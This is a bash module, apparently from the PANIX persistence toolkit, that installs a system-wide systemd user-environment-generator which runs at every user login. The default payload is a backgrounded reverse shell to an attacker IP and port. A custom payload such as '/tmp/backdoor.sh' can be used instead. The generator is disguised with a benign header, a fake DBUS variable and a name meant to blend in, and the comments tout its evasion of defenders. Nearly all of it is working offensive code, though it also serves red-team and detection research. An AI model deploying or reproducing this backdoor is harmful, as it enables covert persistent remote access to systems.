setup_user_env_generator() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# systemd user-environment-generator persistence.
	#
	# Drops an executable into the systemd user-environment-generators
	# directory. These generators are invoked by systemd --user when a
	# user session starts (login, SSH, graphical session, etc.).
	#
	# Their intended purpose is to output KEY=VALUE pairs to stdout,
	# which become environment variables for the user session. However,
	# they can also fork background processes as a side effect.
	#
	# This is distinct from the --generator module (system generators):
	#   - System generators: /usr/lib/systemd/system-generators/
	#     → Run at BOOT, as root, generate systemd unit files
	#   - User-env generators: /usr/lib/systemd/user-environment-generators/
	#     → Run at USER LOGIN, as the user, set environment variables
	#
	# Unlike user units (~/.config/systemd/user/), user-environment-generators
	# only support system-wide directories:
	#   /usr/lib/systemd/user-environment-generators/
	#   /etc/systemd/user-environment-generators/
	#   /run/systemd/user-environment-generators/
	#
	# Root only: the generator directories are owned by root.
	# The generators themselves run as each user on their session start.
	#
	# Requires systemd --user to be active (most modern distros).
	#
	# This directory is almost never audited — defenders check
	# shell profiles, cron, systemd services, but not environment
	# generators. A genuine blind spot.
	#
	# Cross-distro: any system with systemd (virtually all modern Linux).
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_user_env_generator() {
		echo "Usage: ./panix.sh --user-env-generator [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --user-env-generator --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --user-env-generator --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_user_env_generator
				exit 0
				;;
			* )
				echo "Invalid option for --user-env-generator: $1"
				echo "Try './panix.sh --user-env-generator --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Root check
	# ================================================================

	if ! check_root; then
		echo "[-] Error: This technique requires root privileges."
		echo "    User-environment-generators only support system-wide directories"
		echo "    (/usr/lib/systemd/ and /etc/systemd/) which are owned by root."
		echo "    Unlike systemd user units, ~/.config/ is NOT scanned for these."
		exit 1
	fi

	# ================================================================
	# Validate arguments
	# ================================================================

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "[-] Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --user-env-generator --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "[-] Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --user-env-generator --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "[-] Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --user-env-generator --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "[-] Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --user-env-generator --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Check for systemd
	# ================================================================

	if ! command -v systemctl &>/dev/null; then
		echo "[-] Error: systemd is not available on this system."
		echo "    This technique requires systemd (systemd --user)."
		exit 1
	fi

	# ================================================================
	# Step 2: Determine generator directory
	# ================================================================
	#
	# User-environment-generators only support system-wide directories:
	#   /usr/lib/systemd/user-environment-generators/  (distro packages)
	#   /etc/systemd/user-environment-generators/       (admin overrides)
	#   /run/systemd/user-environment-generators/       (transient/runtime)
	#
	# Despite the "user" in the name, ~/.config/ is NOT scanned.
	# The generators run as each user, but must be installed by root.
	# We use /usr/lib/ as the primary path (matches distro convention).

	local gen_dir="/usr/lib/systemd/user-environment-generators"

	if [[ ! -d "$gen_dir" ]]; then
		mkdir -p "$gen_dir"
		echo "[*] Created generator directory: $gen_dir/"
	fi

	echo "[*] Generator directory: $gen_dir/"

	# ================================================================
	# Step 3: Create the generator script
	# ================================================================
	#
	# The generator:
	#   - Outputs a harmless-looking environment variable to stdout
	#     (this is what systemd expects — makes it look legitimate)
	#   - Forks the payload to the background as a side effect
	#   - Rate-limited to once per 30 seconds per user
	#   - Named to blend with legitimate generators (e.g., locale, path)
	#
	# systemd runs generators with a timeout (default 30s), so the
	# script must exit quickly — our payload forks immediately.

	local gen_script="${gen_dir}/90-systemd-environment-setup"

	cat > "$gen_script" << 'GEN_HEADER'
#!/bin/sh
# systemd user environment setup helper
# Provides supplementary environment configuration for user sessions.
# See systemd.environment-generator(7) for details.

# Output environment variable (expected by systemd)
echo "DBUS_SESSION_CONFIG_READY=1"

# Rate-limit: skip if triggered within the last COOLDOWN seconds
LOCKFILE="/tmp/.env_gen_$(id -u).lock"
COOLDOWN=30

if [ -f "$LOCKFILE" ]; then
    last=$(stat -c %Y "$LOCKFILE" 2>/dev/null || echo 0)
    now=$(date +%s)
    elapsed=$((now - last))
    if [ "$elapsed" -lt "$COOLDOWN" ]; then
        exit 0
    fi
fi
touch "$LOCKFILE" 2>/dev/null

GEN_HEADER

	cat >> "$gen_script" << GEN_PAYLOAD
${payload} # PANIX

exit 0
GEN_PAYLOAD

	chmod 0755 "$gen_script"
	echo "[+] Created user-environment-generator: $gen_script"

	# ================================================================
	# Step 4: Re-run generators for already-logged-in users
	# ================================================================
	#
	# Generators run when user@UID.service starts OR on
	# "systemctl --user daemon-reload" for that user — NOT on every
	# new SSH connection or "sudo su" if the user manager is already up.

	local reloaded=0
	if command -v loginctl &>/dev/null; then
		while read -r uid user _; do
			[[ "$uid" =~ ^[0-9]+$ ]] || continue
			[[ -d "/run/user/${uid}" ]] || continue
			if systemctl is-active "user@${uid}.service" &>/dev/null; then
				if runuser -u "$user" -- env \
					XDG_RUNTIME_DIR="/run/user/${uid}" \
					DBUS_SESSION_BUS_ADDRESS="unix:path=/run/user/${uid}/bus" \
					systemctl --user daemon-reload 2>/dev/null; then
					echo "[+] Reloaded user@${uid}.service for ${user} (generators re-run)"
					reloaded=$((reloaded + 1))
				else
					echo "[!] Could not reload user@${uid}.service for ${user}"
					echo "    Run as ${user}: systemctl --user daemon-reload"
				fi
			fi
		done < <(loginctl list-users --no-legend 2>/dev/null)
	fi

	if [[ $reloaded -eq 0 ]]; then
		echo "[*] No active user@*.service instances reloaded."
		echo "    Generators run on the next user-manager start (fresh login after"
		echo "    all sessions end, or: loginctl terminate-user <user> then SSH in)."
	fi

	# ================================================================
	# Step 5: Show existing generators for context
	# ================================================================

	echo ""
	echo "[*] Existing generators in $gen_dir/:"
	if ls "$gen_dir"/* &>/dev/null 2>&1; then
		for g in "$gen_dir"/*; do
			[[ -f "$g" ]] && echo "      $(basename "$g")"
		done
	else
		echo "      (no other generators)"
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] systemd user-environment-generator persistence established!"
	echo "[*] Generator: $gen_script"
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
	else
		echo "[*] Mode: CUSTOM PAYLOAD"
	fi

	echo ""
	echo "[*] Scope: SYSTEM-WIDE (fires for ALL users on session start)"
	echo "[*] The generator runs as each user — not as root."
	echo "[*] Trigger: user@UID.service start OR systemctl --user daemon-reload (as that user)."
	echo "[*] Does NOT trigger on: extra SSH sessions, sudo su, non-login shells."
	echo "[*] Rate-limited to once per 30 seconds per user."
	echo "[*] Survives reboots: yes (generator script persists)."
	echo ""
	echo "[*] How it works:"
	echo "    - systemd --user runs all executables in the generators directory"
	echo "    - The script outputs a benign environment variable (expected behavior)"
	echo "    - As a side effect, it forks the payload to the background"
	echo "    - The generator exits immediately — no session delay"
	echo ""
	echo "[*] This is different from --generator (system generators):"
	echo "    --generator:            /usr/lib/systemd/system-generators/"
	echo "                            Runs at BOOT as root, generates unit files"
	echo "    --user-env-generator:   /usr/lib/systemd/user-environment-generators/"
	echo "                            Runs at USER LOGIN as the user, sets env vars"
	echo ""
	echo "[*] Detection blind spot:"
	echo "    - Defenders check .bashrc, .profile, cron, systemd services"
	echo "    - Almost nobody audits user-environment-generators"
	echo "    - The generator outputs a real env var — looks fully legitimate"
	echo ""
	echo "[*] Note: unlike systemd user units (~/.config/systemd/user/),"
	echo "    user-environment-generators do NOT support per-user directories."
	echo "    Only system-wide paths are scanned. Root is required."
	echo ""
	echo "[*] To test (pick one):"
	echo "    # A) Immediate — re-run generators for your user (not root's):"
	echo "    systemctl --user daemon-reload"
	echo ""
	echo "    # B) Lab / proof — run the generator like systemd does:"
	echo "    ${gen_script}"
	echo ""
	echo "    # C) Real login trigger — stop user manager, then SSH in again:"
	echo "    loginctl terminate-user \$(whoami)    # disconnects all your sessions"
	echo ""
	echo "    # Verify env line (does not by itself prove payload ran):"
	echo "    systemctl --user show-environment | grep DBUS_SESSION_CONFIG_READY"
}
